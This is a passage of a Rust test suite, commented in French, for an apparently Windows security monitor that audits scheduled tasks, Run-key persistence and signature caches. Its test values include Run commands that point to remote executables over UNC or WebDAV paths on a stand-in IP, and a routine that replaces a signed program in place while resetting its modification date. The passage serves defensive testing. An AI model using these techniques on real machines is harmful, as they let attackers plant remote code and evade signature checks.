/// R2 : deux commandes qui diffèrent au-delà de la borne donnent des entrées différentes, et la troncature rend l'entrée suspecte
#[test]
fn taches_commande_tronquee_comparable() {
    use crate::persistance::{entrees_de_tache as e, evaluer, ActionTache as A};
    let long = |fin: &str| A::Exec("x".into(), "a".repeat(5000) + fin);
    let (mut l1, mut l2) = (Vec::new(), Vec::new());
    e(&mut l1, r"\d", true, &[long("un")]);
    e(&mut l2, r"\d", true, &[long("deux")]);
    assert!(l1[0].commande.chars().count() < 4300, "commande bornée");
    assert_ne!(l1[0].commande, l2[0].commande, "changement au-delà de la borne visible");
    assert!(evaluer(&l1[0]).contains("tronquée"), "entrée suspecte");
    let mut l3 = Vec::new();
    e(&mut l3, r"\e", true, &[A::Exec("x".into(), "a".repeat(100))]);
    assert!(!evaluer(&l3[0]).contains("tronquée"));
}

/// R3 : une tâche dont la commande imite une anomalie n'en est pas une : ni exemptée du plafond ni « élément anormal »
#[test]
fn taches_anomalie_jamais_deduite_du_texte() {
    use crate::commun::EntreeDemarrage as E;
    use crate::persistance::{entrees_de_tache as e, evaluer, garder_taches_non_vues, plafonner_nouvelles_taches as p, ActionTache as A, ANOMALIE_TACHES};
    let imite = format!("{ANOMALIE_TACHES}lien non suivi");
    let mut l = Vec::new();
    for i in 0..40 {
        e(&mut l, &format!(r"\t{i}"), true, &[A::Exec(imite.clone(), "".into())]);
    }
    assert!(l.iter().all(|x| !x.anomalie));
    assert!(!evaluer(&l[0]).contains("élément anormal"));
    p(&Default::default(), &mut l, 16, &mut Default::default(), 1);
    assert_eq!(l.iter().filter(|x| !x.anomalie).count(), 16, "plafond appliqué");
    let mut faux = vec![E { cle: "Tâche planifiée|x".into(), categorie: "Tâche planifiée".into(), nom: r"\(relevé incomplet : x)".into(), commande: imite, ..Default::default() }];
    assert!(!garder_taches_non_vues(&Default::default(), &mut faux), "pas un relevé incomplet");
}

/// S106-05, S106-13 : au-delà du plafond, les plus anciennes d'abord, celles de \Microsoft avant ; connues et anomalies intactes ; pas de famine
#[test]
fn taches_nouvelles_plafonnees() {
    use crate::commun::EntreeDemarrage as E;
    use crate::persistance::plafonner_nouvelles_taches as p;
    let t = |nom: &str| E { cle: format!("Tâche planifiée|{nom}"), categorie: "Tâche planifiée".into(), nom: nom.into(), commande: "x".into(), ..Default::default() };
    let anomalie = |nom: &str| E { anomalie: true, ..t(nom) };
    let connue = t(r"\connue");
    let reference: std::collections::HashMap<String, E> = [(connue.cle.clone(), connue.clone())].into_iter().collect();
    let run = E { cle: "Run|p".into(), categorie: "Run".into(), nom: "p".into(), commande: "p.exe".into(), ..Default::default() };
    let mut attente = std::collections::HashMap::new();
    let mut r = vec![connue.clone(), t(r"\n1"), t(r"\n2"), t(r"\n3"), anomalie(r"\lien"), run];
    p(&reference, &mut r, 2, &mut attente, 1);
    let noms: Vec<&str> = r.iter().map(|e| e.nom.as_str()).collect();
    assert!(noms.contains(&r"\connue") && noms.contains(&r"\lien") && noms.contains(&"p"), "{noms:?}");
    assert!(noms.contains(&r"\n1") && noms.contains(&r"\n2") && !noms.contains(&r"\n3"), "{noms:?}");
    assert!(r.iter().any(|e| e.nom.contains("plafonnées") && e.anomalie), "{noms:?}");
    // Tour suivant : n1 et n2 sont connues ; une tâche vue avant passe devant une rafale de noms mieux classés
    let reference2: std::collections::HashMap<String, E> = [t(r"\n1"), t(r"\n2")].into_iter().map(|e| (e.cle.clone(), e)).collect();
    let mut r = vec![t(r"\a1"), t(r"\a2"), t(r"\a3"), t(r"\n3")];
    p(&reference2, &mut r, 1, &mut attente, 2);
    assert!(r.iter().any(|e| e.nom == r"\n3") && !r.iter().any(|e| e.nom == r"\a1"), "la plus ancienne d'abord, pas de famine");
    assert!(!attente.contains_key(&t(r"\n3").cle), "levée : plus en attente");
    assert!(attente.contains_key(&t(r"\a1").cle), "les autres attendent");
    // Tâche supprimée pendant son attente : oubliée
    let mut r = vec![t(r"\a2"), t(r"\a3")];
    p(&reference2, &mut r, 1, &mut attente, 3);
    assert!(!attente.contains_key(&t(r"\a1").cle), "supprimée : oubliée");
    // S4 : relevé incomplet : une tâche absente garde son rang
    let mut a4: std::collections::HashMap<String, u64> = [(t(r"\cible").cle, 1)].into_iter().collect();
    let mut r = vec![t(r"\a1"), anomalie(r"\(relevé incomplet : délai)")];
    p(&Default::default(), &mut r, 5, &mut a4, 2);
    assert_eq!(a4.get(&t(r"\cible").cle), Some(&1), "rang gardé");
    let mut r = vec![t(r"\a1"), t(r"\a2"), t(r"\cible")];
    p(&Default::default(), &mut r, 1, &mut a4, 3);
    assert!(r.iter().any(|e| e.nom == r"\cible") && !r.iter().any(|e| e.nom == r"\a1"), "elle passe devant la rafale");
    // T1 : sur un relevé incomplet, l'attente reste bornée
    let mut a5: std::collections::HashMap<String, u64> = (0..20_002).map(|i| (format!("ancien{i}"), 1)).collect();
    let mut r = vec![t(r"\présente"), anomalie(r"\(relevé incomplet : délai)")];
    p(&Default::default(), &mut r, 5, &mut a5, 2);
    assert!(a5.len() <= 1, "élaguée au-delà de la borne : {}", a5.len());
    // \Microsoft d'abord, quel que soit l'ordre
    let mut a2 = std::collections::HashMap::new();
    let mut r = vec![t(r"\AAA"), t(r"\Microsoft\Windows\x")];
    p(&Default::default(), &mut r, 1, &mut a2, 1);
    assert!(r.iter().any(|e| e.nom == r"\Microsoft\Windows\x") && !r.iter().any(|e| e.nom == r"\AAA"));
    // Sous le plafond : rien retiré, pas d'entrée, plus rien en attente
    let mut a3 = std::collections::HashMap::new();
    let mut r2 = vec![connue, t(r"\n1")];
    p(&reference, &mut r2, 2, &mut a3, 1);
    assert_eq!(r2.len(), 2);
    assert!(a3.is_empty());
}

/// S1 : un nom à points ou espaces finaux, ou à surrogate seul, existe sous son nom exact, même si un chemin ordinaire le dit absent
#[test]
fn taches_fichier_hostile_existe_tel_quel() {
    use std::os::windows::ffi::OsStringExt;
    let d = dossier_taches("hostile");
    let mut surrogate: Vec<u16> = "s".encode_utf16().collect();
    surrogate.push(0xD800);
    for nom in [std::ffi::OsString::from("pts..."), std::ffi::OsString::from("esp   "), std::ffi::OsString::from_wide(&surrogate), std::ffi::OsString::from("normal")] {
        let mut exact = std::ffi::OsString::from(r"\\?\");
        exact.push(d.as_os_str());
        exact.push(r"\");
        exact.push(&nom);
        std::fs::write(std::path::PathBuf::from(&exact), "x").unwrap();
        assert!(crate::persistance::existe_tel_quel(&d.join(&nom)), "{nom:?}");
    }
    assert!(!crate::persistance::existe_tel_quel(&d.join("absent")));
    // Le chemin réel de l'entrée arrive à la fonction : chacun peut être nommé
    let mut vus = 0;
    let mut b = bornes_taches();
    b.anomalies = 10;
    crate::persistance::examiner_dossier_taches(&d, &b, &mut |_, p| { if crate::persistance::existe_tel_quel(p) { vus += 1; } crate::persistance::Fichier::Enregistre });
    assert_eq!(vus, 4);
    let mut exact = std::ffi::OsString::from(r"\\?\");
    exact.push(d.as_os_str());
    std::fs::remove_dir_all(std::path::PathBuf::from(exact)).unwrap();
}

/// S2 : deux entrées de même clé, commandes différentes : la seconde ne disparaît pas sans signal ; le relevé garde la première
#[test]
fn taches_doublon_signale() {
    use crate::commun::EntreeDemarrage as E;
    use crate::persistance::dedupliquer_releve as d;
    let t = |c: &str| E { cle: r"Tâche planifiée|\a".into(), categorie: "Tâche planifiée".into(), nom: r"\a".into(), commande: c.into(), ..Default::default() };
    let r = d(vec![t("un"), t("deux"), t("trois")]);
    assert_eq!(r[0].commande, "un");
    assert_eq!(r.iter().filter(|e| e.anomalie).count(), 1, "une seule entrée par nom, libellé stable");
    assert!(r.iter().any(|e| e.anomalie && e.nom.contains("doublon")));
    assert_eq!(d(vec![t("un"), t("un")]).len(), 1, "même commande : pas d'anomalie");
    // T2 : au plus 16, puis une entrée générique
    let paires = |i: usize| { let c = format!(r"Tâche planifiée|\b{i}"); vec![E { cle: c.clone(), categorie: "Tâche planifiée".into(), nom: format!(r"\b{i}"), commande: "un".into(), ..Default::default() }, E { cle: c, categorie: "Tâche planifiée".into(), nom: format!(r"\b{i}"), commande: "deux".into(), ..Default::default() }] };
    let r = d((0..500).flat_map(paires).collect());
    assert_eq!(r.iter().filter(|e| e.anomalie && e.nom.ends_with(": doublon")).count(), 16, "plafond");
    assert_eq!(r.iter().filter(|e| e.anomalie && e.nom.contains("au-delà du plafond")).count(), 1, "une entrée générique");
    let run = |c: &str| E { cle: "Run|p".into(), categorie: "Run".into(), nom: "p".into(), commande: c.into(), ..Default::default() };
    assert_eq!(d(vec![run("a"), run("b")]).len(), 1, "autres catégories : inchangé");
}

/// R7, S106-15 : seule une panne laisse sans conclusion
#[test]
fn taches_verdict_reverification() {
    use crate::persistance::{verdict_reverification as v, Fichier as F};
    assert_eq!(v(0x8007_0002), F::SansTache);
    assert_eq!(v(0x8007_0003), F::SansTache);
    assert_eq!(v(0x8007_007B), F::SansTache, "nom invalide");
    assert_eq!(v(0x8007_0057), F::SansTache, "nom trop long");
    assert_eq!(v(0x8007_0005), F::NonLisible, "accès refusé");
    assert_eq!(v(0x8007_06BA), F::Inconnu, "panne du Planificateur");
    assert_eq!(v(0x8001_0108), F::Inconnu, "objet COM déconnecté");
    assert_eq!(v(0x8004_1321), F::NonLisible, "SCHED_E : image de tâche corrompue");
    use crate::persistance::examiner_dossier_taches as x;
    let d = dossier_taches("nonlisible");
    std::fs::write(d.join("f"), "x").unwrap();
    assert_eq!(x(&d, &bornes_taches(), &mut |_, _| F::NonLisible), [(r"\f".to_string(), "tâche enregistrée non lisible".to_string())]);
    std::fs::remove_dir_all(&d).unwrap();
}

/// Le vrai Planificateur répond ; pas d'incomplet sur un poste ordinaire ; chaque tâche a un chemin
#[test]
fn taches_planificateur_repond() {
    let r = std::thread::spawn(|| {
        let _com = crate::persistance::ComFil::nouveau();
        let mut n = 0usize;
        let l = crate::persistance::lire_taches_planificateur(&mut |c, _, _| {
            assert!(c.starts_with('\\'), "{c}");
            n += 1;
        });
        (l.vus, l.incomplet, n)
    }).join().unwrap();
    assert!(r.1.is_empty() || r.1.iter().all(|q| *q == "définition illisible" || *q == "lecture partielle"), "{:?}", r.1);
    assert!(r.2 > 0, "aucune tâche relevée");
    assert!(r.0.iter().all(|c| *c == c.to_lowercase()), "chemins en minuscules");
}

/// D1 : relevé tronqué puis complet : aucune alerte pour une tâche connue ; une anomalie reste dite en apprentissage (S103-02)
#[test]
fn taches_releve_incomplet_garde_la_reference() {
    use crate::commun::EntreeDemarrage as E;
    use crate::persistance::{comparer, garder_taches_non_vues as g, ANOMALIE_TACHES};
    let incomplet_nom = |x: E| E { anomalie: true, ..x };
    let t = |nom: &str, c: &str| E { cle: format!("Tâche planifiée|{nom}"), categorie: "Tâche planifiée".into(), nom: nom.into(), commande: c.into(), ..Default::default() };
    let connue = t(r"\Microsoft\Connue", "a.exe");
    let reference: std::collections::HashMap<String, E> = [(connue.cle.clone(), connue.clone())].into_iter().collect();
    let incomplet = incomplet_nom(t(r"\(relevé incomplet : éléments)", &format!("{ANOMALIE_TACHES}relevé incomplet")));
    let mut r = vec![incomplet.clone()];
    assert!(g(&reference, &mut r), "incomplet");
    assert!(r.iter().any(|e| e.cle == connue.cle), "tâche connue gardée");
    let mut complet = vec![connue.clone()];
    assert!(!g(&reference, &mut complet));
    let mut sans = Vec::new();
    assert!(!g(&reference, &mut sans), "relevé complet : une tâche disparue sort");
    assert!(sans.is_empty());
    // Une anomalie autre qu'un relevé incomplet ne garde rien
    let mut lien = vec![incomplet_nom(t(r"\boucle", &format!("{ANOMALIE_TACHES}lien non suivi")))];
    assert!(!g(&reference, &mut lien));
    let (alertes, _) = comparer(&Default::default(), &mut lien, true, &mut Default::default());
    assert_eq!(alertes.len(), 1, "anomalie dite pendant l'apprentissage");
    let mut normale = vec![t(r"\autre", "b.exe")];
    assert!(comparer(&Default::default(), &mut normale, true, &mut Default::default()).0.is_empty(), "le reste s'apprend en silence");
}

/// S103-10 : le premier relevé termine l'apprentissage, même incomplet (`verifier` n'est pas exécutable en test : contrôle du
/// source) ; ensuite une clé Run nouvelle lève PER-001 malgré un relevé des tâches incomplet
#[test]
fn taches_releve_incomplet_laisse_alerter_le_reste() {
    use crate::commun::EntreeDemarrage as E;
    use crate::persistance::{comparer, garder_taches_non_vues, ANOMALIE_TACHES};
    assert!(include_str!("persistance.rs").contains("        self.apprentissage = false;\n") || include_str!("persistance.rs").contains("        self.apprentissage = false;\r\n"));
    let mut r = vec![
        E { anomalie: true, cle: "Tâche planifiée|i".into(), categorie: "Tâche planifiée".into(), nom: r"\(relevé incomplet : éléments)".into(), commande: format!("{ANOMALIE_TACHES}x"), ..Default::default() },
        E { cle: "Run|p".into(), categorie: "Run".into(), nom: "p".into(), commande: "p.exe".into(), ..Default::default() },
    ];
    assert!(garder_taches_non_vues(&Default::default(), &mut r));
    let (alertes, _) = comparer(&Default::default(), &mut r, false, &mut Default::default());
    assert!(alertes.iter().any(|a| a.destination.starts_with("Run")), "clé Run nouvelle signalée");
}

/// S103-06 : hors délai depuis plus de 30 min, le relevé n'est plus « partiel »
#[test]
fn taches_releve_bloque_apres_30_min() {
    use crate::persistance::releve_bloque as b;
    use std::time::Duration as D;
    assert!(!b(None));
    assert!(!b(Some(D::from_secs(1800))));
    assert!(b(Some(D::from_secs(1801))));
    let s = include_str!("moniteur.rs");
    assert!(s.contains("persistance.bloque_depuis_longtemps()"), "collecte non passée indisponible");
    assert!(s.contains("natif::empreinte_a_echeance(chemin)"), "S103-07 : empreinte sous le verrou, sans échéance");
    assert!(include_str!("persistance.rs").contains("l.extend(p.lock().unwrap().iter().cloned());"), "ce qui a été lu est perdu");
    let n = include_str!("natif.rs");
    assert!(n.contains("signataire_a_echeance(chemin).ok().flatten()"), "lecture sans échéance");
    assert!(s.contains("blocage::empreinte_hosts_lue().and_then("), "S104-02 : hosts sans échéance");
    assert!(include_str!("hygiene.rs").contains("lecture_fichier(\"leurre\""), "S104-02 : leurres sans échéance");
    assert!(include_str!("reponse.rs").contains("garde_critique(natif::binaire_windows_lu(chemin))"), "S104-01 : garde sans décision testée");
    let a = include_str!("apprentissage.rs");
    assert!(a.contains("let lue = crate::natif::signataire_a_echeance(chemin).ok()?;") && a.contains(".unwrap_or_else(|| \"non signé\".into())"), "D2 : hors délai en cache");
    assert!(include_str!("vol_donnees.rs").contains("en_cache_de_signature(cache, chemin, || crate::natif::signataire_a_echeance(chemin).ok()).flatten()"), "D2 : hors délai en cache");
    // en_cache_de_signature : un calcul sans réponse (hors délai) n'est jamais gardé
    assert!(n.contains("let v = calcul()?;"), "D2 : hors délai en cache");
}

fn lecture_lente(ms: u64, valeur: &str) -> impl FnOnce() -> Option<String> + Send + 'static {
    let v = valeur.to_string();
    move || {
        std::thread::sleep(std::time::Duration::from_millis(ms));
        Some(v)
    }
}

/// S103-07, relecture de #104, D2 et D3 : une lecture par clé, résultat tardif gardé, plafond de lectures
#[test]
fn lecteur_une_lecture_par_cle_et_resultat_tardif() {
    use crate::natif::{HorsDelai, Lecteur};
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::time::Duration as D;
    let l = Lecteur::nouveau(2, D::from_millis(30), D::from_secs(60), D::from_secs(60));
    assert_eq!(l.lire("a", lecture_lente(300, "tard")), Err(HorsDelai));
    static RELANCE: AtomicBool = AtomicBool::new(false);
    let t = std::time::Instant::now();
    assert_eq!(l.lire("a", || { RELANCE.store(true, Ordering::SeqCst); None }), Err(HorsDelai));
    assert!(t.elapsed() < D::from_millis(25), "en cours : réponse immédiate, sans attendre");
    assert!(!RELANCE.load(Ordering::SeqCst), "pas de seconde lecture sur la même clé");
    assert_eq!(l.lire("b", lecture_lente(300, "b")), Err(HorsDelai));
    let t = std::time::Instant::now();
    assert_eq!(l.lire("c", || Some("c".into())), Err(HorsDelai), "plafond atteint");
    assert!(t.elapsed() < D::from_millis(25));
    std::thread::sleep(D::from_millis(500));
    assert_eq!(l.lire("a", || None), Ok(Some("tard".to_string())), "résultat tardif pris au prochain appel");
    assert_eq!(l.lire("c", || Some("c".into())), Ok(Some("c".to_string())), "plafond redescendu");
}

/// D3 : le budget d'attente borne le retard, quel que soit le nombre de fichiers
#[test]
fn lecteur_budget_d_attente() {
    use crate::natif::Lecteur;
    use std::time::Duration as D;
    let l = Lecteur::nouveau(50, D::from_millis(100), D::from_millis(250), D::from_secs(60));
    let t = std::time::Instant::now();
    for i in 0..20 {
        assert!(l.lire(&format!("f{i}"), lecture_lente(800, "x")).is_err());
    }
    assert!(t.elapsed() < D::from_millis(600), "attente bornée par le budget : {:?}", t.elapsed());
    assert!(t.elapsed() >= D::from_millis(200), "le budget est bien attendu : {:?}", t.elapsed());
    // Fenêtre écoulée : le budget repart, sinon toute première lecture répondrait « hors délai » pour toujours
    let l = Lecteur::nouveau(50, D::from_millis(300), D::from_millis(50), D::from_millis(100));
    assert!(l.lire("a", lecture_lente(800, "x")).is_err(), "budget consommé");
    std::thread::sleep(D::from_millis(150));
    assert_eq!(l.lire("b", lecture_lente(10, "b")), Ok(Some("b".to_string())), "budget reparti");
}

/// S104-01 : hors délai, un chemin critique reste protégé ; D1 : `binaire_windows` ne fait pas confiance
#[test]
fn garde_critique_fermee_hors_delai() {
    use crate::natif::{decision_binaire_windows as d, HorsDelai};
    use crate::reponse::garde_critique;
    assert!(garde_critique(Err(HorsDelai)));
    assert!(garde_critique(Ok(true)));
    assert!(!garde_critique(Ok(false)));
    assert_eq!(d(Err(HorsDelai), &|| Ok(true)), Err(HorsDelai));
    assert_eq!(d(Ok(None), &|| Err(HorsDelai)), Err(HorsDelai));
    assert_eq!(d(Ok(Some("Microsoft Windows".into())), &|| Ok(false)), Ok(true));
    assert_eq!(d(Ok(Some("Autre".into())), &|| Ok(false)), Ok(false));
    assert_eq!(d(Ok(None), &|| Ok(true)), Ok(true));
}

/// S103-07 : lecture hors délai : non signé, rien en cache ; la lecture rétablie donne le signataire
#[test]
fn signature_hors_delai_sans_confiance() {
    use crate::moniteur::signataire_cache_avec as s;
    use crate::natif::HorsDelai;
    let exe = std::env::current_exe().unwrap();
    let c = exe.to_string_lossy().to_string();
    let appels = std::cell::Cell::new(0);
    let bloque = |_: &str| { appels.set(appels.get() + 1); Err(HorsDelai) };
    let catalogue = |_: &str| Ok(false);
    let mut cache = std::collections::HashMap::new();
    assert_eq!(s(&mut cache, "", &c, 1000, u64::MAX, &bloque, &catalogue), "");
    assert_eq!(s(&mut cache, "", &c, 1001, u64::MAX, &bloque, &catalogue), "");
    assert_eq!(appels.get(), 2, "pas de cache : le résultat tardif sera pris dès qu'il arrive");
    assert!(!cache.keys().any(|k| k.ends_with("|échec")), "pas d'échec durable");
    // Le hors délai n'est pas un échec définitif : la lecture rétablie donne le signataire, malgré un cache d'échec sans limite
    let lue = |_: &str| Ok(Some("Éditeur".to_string()));
    assert_eq!(s(&mut cache, "", &c, 1600, u64::MAX, &lue, &catalogue), "Éditeur");
}

/// Fichier remplacé en place (même chemin, même taille), date de modification remise à l'identique comme le fait
/// SetFileTime avec le seul droit d'écrire les attributs
fn remplacer_en_gardant_la_date(f: &std::path::Path, contenu: &[u8]) {
    let date = std::fs::metadata(f).unwrap().modified().unwrap();
    std::fs::write(f, contenu).unwrap();
    std::fs::OpenOptions::new().write(true).open(f).unwrap().set_modified(date).unwrap();
    assert_eq!(std::fs::metadata(f).unwrap().modified().unwrap(), date, "date remise à l'identique");
}

/// Audit du 2026-11-23, B-2-01 : les caches de signature avaient pour clé chemin + date de modification, qu'un compte
/// standard règle (SetFileTime) : un programme remplacé au même chemin gardait l'éditeur de l'ancien
#[test]
fn audit_b_2_01_programme_remplace_meme_date_reverifie() {
    use crate::moniteur::signataire_cache_avec as s;
    let d = std::env::temp_dir().join(format!("d4t-b201-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    let f = d.join("outil.exe");
    std::fs::write(&f, b"MZ programme signe d'origine").unwrap();
    let c = f.to_string_lossy().to_string();
    let catalogue = |_: &str| Ok(false);
    let mut cache = std::collections::HashMap::new();
    let signe = |_: &str| Ok(Some("Éditeur".to_string()));
    assert_eq!(s(&mut cache, "", &c, 1000, u64::MAX, &signe, &catalogue), "Éditeur");
    // Même chemin, même taille, même date : autre contenu, que la vérification trouve non signé
    let cle_avant = crate::natif::cle_signature(&c).expect("clé lisible");
    remplacer_en_gardant_la_date(&f, b"MZ programme malveillant!!!");
    let non_signe = |_: &str| Ok(None);
    assert_eq!(s(&mut cache, "", &c, 1001, u64::MAX, &non_signe, &catalogue), "", "l'éditeur de l'ancien fichier ne doit pas être repris");
    assert_ne!(crate::natif::cle_signature(&c).unwrap(), cle_avant);
    // Même décision pour le cache commun de l'apprentissage et du vol de données
    let cache2 = std::sync::Mutex::new(std::collections::HashMap::new());
    assert_eq!(crate::natif::en_cache_de_signature(&cache2, &c, || Some("A".to_string())).as_deref(), Some("A"));
    assert_eq!(crate::natif::en_cache_de_signature(&cache2, &c, || Some("autre".to_string())).as_deref(), Some("A"), "fichier inchangé : repris du cache");
    remplacer_en_gardant_la_date(&f, b"MZ troisieme contenu, meme..");
    assert_eq!(crate::natif::en_cache_de_signature(&cache2, &c, || Some("B".to_string())).as_deref(), Some("B"));
    // Fichier changé PENDANT la vérification : la valeur n'est pas gardée
    let f2 = f.clone();
    assert_eq!(crate::natif::en_cache_de_signature(&cache2, &c, || { remplacer_en_gardant_la_date(&f2, b"MZ change pendant la lecture"); Some("C".to_string()) }).as_deref(), Some("B"));
    remplacer_en_gardant_la_date(&f, b"MZ encore un autre contenu..");
    let _ = crate::natif::en_cache_de_signature(&cache2, &c, || { remplacer_en_gardant_la_date(&f2, b"MZ et encore pendant le cal."); Some("C".to_string()) });
    assert_eq!(crate::natif::en_cache_de_signature(&cache2, &c, || Some("D".to_string())).as_deref(), Some("D"), "valeur lue pendant un remplacement : jamais gardée");
    let _ = std::fs::remove_dir_all(&d);
}

/// B-2-01, décision pure : même chemin et même date, fichier différent : entrée de cache différente ; sans USN,
/// l'empreinte du contenu ; ni l'un ni l'autre : rien en cache
#[test]
fn audit_b_2_01_cle_de_cache_infalsifiable() {
    use crate::natif::{cle_signature_avec as cle, usn_de_l_enregistrement, IdentiteFichier};
    let a = IdentiteFichier { volume: 7, id: [1; 16], usn: 1000, taille: 10, ecriture: 5, changement: 5 };
    let b = IdentiteFichier { usn: 1001, ..a.clone() };
    let pas_d_empreinte = || None;
    assert_ne!(cle("C:\\x.exe", Some(&a), &pas_d_empreinte), cle("C:\\x.exe", Some(&b), &pas_d_empreinte), "même date, autre USN");
    assert!(cle("C:\\x.exe", Some(&a), &pas_d_empreinte).is_some());
    let sans_usn = IdentiteFichier { usn: 0, ..a.clone() };
    assert_eq!(cle("C:\\x.exe", Some(&sans_usn), &|| Some("aa".into())).as_deref(), Some("C:\\x.exe|sha256:aa"));
    assert_ne!(cle("C:\\x.exe", Some(&sans_usn), &|| Some("aa".into())), cle("C:\\x.exe", Some(&sans_usn), &|| Some("bb".into())), "même date, autre contenu");
    assert_eq!(cle("C:\\x.exe", Some(&sans_usn), &pas_d_empreinte), None, "ni USN ni empreinte : pas de cache");
    assert_eq!(cle("C:\\x.exe", None, &pas_d_empreinte), None);
    assert_eq!(cle("C:\\x.exe", None, &|| Some("aa".into())), None, "identité illisible : pas de cache, même avec une empreinte");
    // Relecture de #277 : repli sur l'empreinte borné à 64 Mo ; au-delà, pas de cache (et l'empreinte n'est pas calculée)
    use crate::natif::TAILLE_MAX_EMPREINTE_CLE as max;
    let calculee = std::cell::Cell::new(false);
    let compter = || { calculee.set(true); Some("aa".to_string()) };
    assert!(cle("C:\\x.exe", Some(&IdentiteFichier { taille: max, ..sans_usn.clone() }), &compter).is_some(), "64 Mo : empreinte");
    calculee.set(false);
    assert_eq!(cle("C:\\x.exe", Some(&IdentiteFichier { taille: max + 1, ..sans_usn.clone() }), &compter), None, "au-delà de 64 Mo : pas de cache");
    assert!(!calculee.get(), "empreinte calculée pour un gros fichier");
    assert_eq!(cle("C:\\x.exe", Some(&IdentiteFichier { taille: 1 << 40, usn: 5, ..sans_usn.clone() }), &compter).is_some(), true, "avec USN : taille sans effet");
    // Enregistrements USN : V2 (Usn à l'octet 24), V3 (octet 40), autre version ou trop court : 0
    let mut v2 = vec![0u8; 64];
    v2[4] = 2;
    v2[24..32].copy_from_slice(&77i64.to_le_bytes());
    assert_eq!(usn_de_l_enregistrement(&v2), 77);
    let mut v3 = vec![0u8; 80];
    v3[4] = 3;
    v3[40..48].copy_from_slice(&88i64.to_le_bytes());
    assert_eq!(usn_de_l_enregistrement(&v3), 88);
    assert_eq!(usn_de_l_enregistrement(&v3[..44]), 0);
    assert_eq!(usn_de_l_enregistrement(&[]), 0);
    let mut v4 = v2.clone();
    v4[4] = 4;
    assert_eq!(usn_de_l_enregistrement(&v4), 0);
    // Sur disque : identité lue par handle ; le journal du volume système est normalement actif
    let exe = std::env::current_exe().unwrap().to_string_lossy().to_string();
    let i = crate::natif::identite_fichier(&exe).expect("identité lisible");
    assert!(i.taille > 0 && i.id != [0; 16], "{i:?}");
    println!("USN de l'exécutable de test : {} (0 : journal inactif, l'empreinte prend le relais)", i.usn);
}

/// Audit du 2026-11-23, A-5-1 : lecteur de Windows tiré de SystemRoot sans `[..2]` qui panique (valeur vide, d'un octet,
/// caractère de plusieurs octets en tête) ; plus aucune découpe de `dossier_windows()` dans le service
#[test]
fn audit_a_5_1_lecteur_systeme_sans_panique() {
    use crate::natif::lecteur_de;
    assert_eq!(lecteur_de(r"D:\Windows"), "D:");
    assert_eq!(lecteur_de(r"c:\windows"), "c:");
    for repli in ["", "C", "€", r"€:\Windows", "é:", r"\\serveur\Windows", r"\Windows", "1:", ":"] {
        assert_eq!(lecteur_de(repli), "C:", "{repli:?}");
    }
    torturer_texte(r"C:\Windows", &mut |t| { let _ = lecteur_de(t); });
    assert_eq!(crate::natif::lecteur_systeme().len(), 2);
    for (nom, source) in [("hygiene.rs", include_str!("hygiene.rs")), ("persistance.rs", include_str!("persistance.rs")),
                          ("vol_donnees.rs", include_str!("vol_donnees.rs")), ("natif.rs", include_str!("natif.rs"))] {
        let s = source.replace(char::is_whitespace, "");
        assert!(!s.contains("dossier_windows()[..") && !s.contains("dossier_windows().get(..") && !s.contains("systeme[..2]"),
            "{nom} : découpe du dossier de Windows au lieu de natif::lecteur_systeme()");
    }
}

/// Audit du 2026-11-29 (D-5) : le relevé de persistance n'ouvre jamais, en SYSTEM, la cible réseau d'une entrée posée par
/// un utilisateur ; l'entrée garde la remarque « NON SIGNÉ ». Témoins : fichier local présent lu, fichier absent non lu
#[test]
fn audit_d_5_cible_reseau_du_releve_jamais_ouverte() {
    let evaluer = |commande: &str| {
        let mut l = Vec::new();
        crate::persistance::ajouter(&mut l, "essai:d5", "Run (essai)", "Outil", commande);
        let mut e = l.into_iter().next().expect("entrée");
        let mut lue = false;
        crate::persistance::evaluer_entree(&mut e, &mut |_| { lue = true; "Éditeur".into() });
        (e, lue)
    };
    let t = std::time::Instant::now();
    for commande in [r"\\192.0.2.1\p\outil.exe", r"\\192.0.2.1@80\DavWWWRoot\outil.exe", "//192.0.2.1/p/outil.exe"] {
        let (e, lue) = evaluer(commande);
        assert!(!lue, "{commande} : signature lue");
        assert_eq!(e.signataire, "", "{commande} : non signé (réseau)");
        assert!(e.remarque.contains("NON SIGNÉ"), "{commande} : {}", e.remarque);
    }
    assert!(t.elapsed() < std::time::Duration::from_secs(2), "aucune tentative de connexion");
    // Témoins : le fichier local est lu, le fichier local absent ne l'est pas
    let present = std::env::current_exe().unwrap().to_string_lossy().to_string();
    let (e, lue) = evaluer(&format!("\"{present}\""));
    assert!(lue && e.signataire == "Éditeur", "{}", e.signataire);
    let (e, lue) = evaluer(r"C:\d4t-dossier-absent\outil.exe");
    assert!(!lue && e.signataire == "?", "{}", e.signataire);
}

/// Relecture et audit de #336 : une barre oblique, un dossier interdit au service ou un lien ne font jamais disparaître
/// « NON SIGNÉ », et un nom relatif à la racine ne fait jamais suivre un lien
#[test]
fn audit_d_5_absence_seule_fait_taire_la_remarque() {
    let evaluer = |commande: &str| {
        let mut l = Vec::new();
        crate::persistance::ajouter(&mut l, "essai:d5", "Run (essai)", "Outil", commande);
        let mut e = l.into_iter().next().expect("entrée");
        let mut lue = false;
        crate::persistance::evaluer_entree(&mut e, &mut |_| { lue = true; String::new() });
        (e, lue)
    };
    let d = std::env::temp_dir().join(format!("d4t-d5-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(d.join("reel")).unwrap();
    std::fs::write(d.join("reel").join("outil.exe"), b"temoin").unwrap();
    let present = d.join("reel").join("outil.exe").to_string_lossy().to_string();
    // Barres obliques : même fichier, même remarque
    for commande in [present.clone(), present.replace('\\', "/")] {
        let (e, lue) = evaluer(&format!("\"{commande}\""));
        assert!(lue && e.remarque.contains("NON SIGNÉ"), "{commande} : {} {}", e.signataire, e.remarque);
    }
    // Derrière une jonction : jamais « ? », et la signature n'est pas lue (S336-11)
    let jonction = d.join("lien");
    let cree = std::process::Command::new("cmd.exe").arg("/c").arg("mklink").arg("/J").arg(&jonction).arg(d.join("reel")).output().unwrap();
    assert!(cree.status.success(), "jonction d'essai non créée");
    let (e, lue) = evaluer(&format!("\"{}\"", jonction.join("outil.exe").display()));
    assert!(!lue && e.remarque.contains("NON SIGNÉ"), "jonction : {} {}", e.signataire, e.remarque);
    // Témoin : fichier ou dossier absent, seul cas muet
    for absent in [d.join("reel").join("absent.exe"), d.join("absent").join("outil.exe")] {
        let (e, lue) = evaluer(&format!("\"{}\"", absent.display()));
        assert!(!lue && e.signataire == "?", "{} : {}", absent.display(), e.signataire);
    }
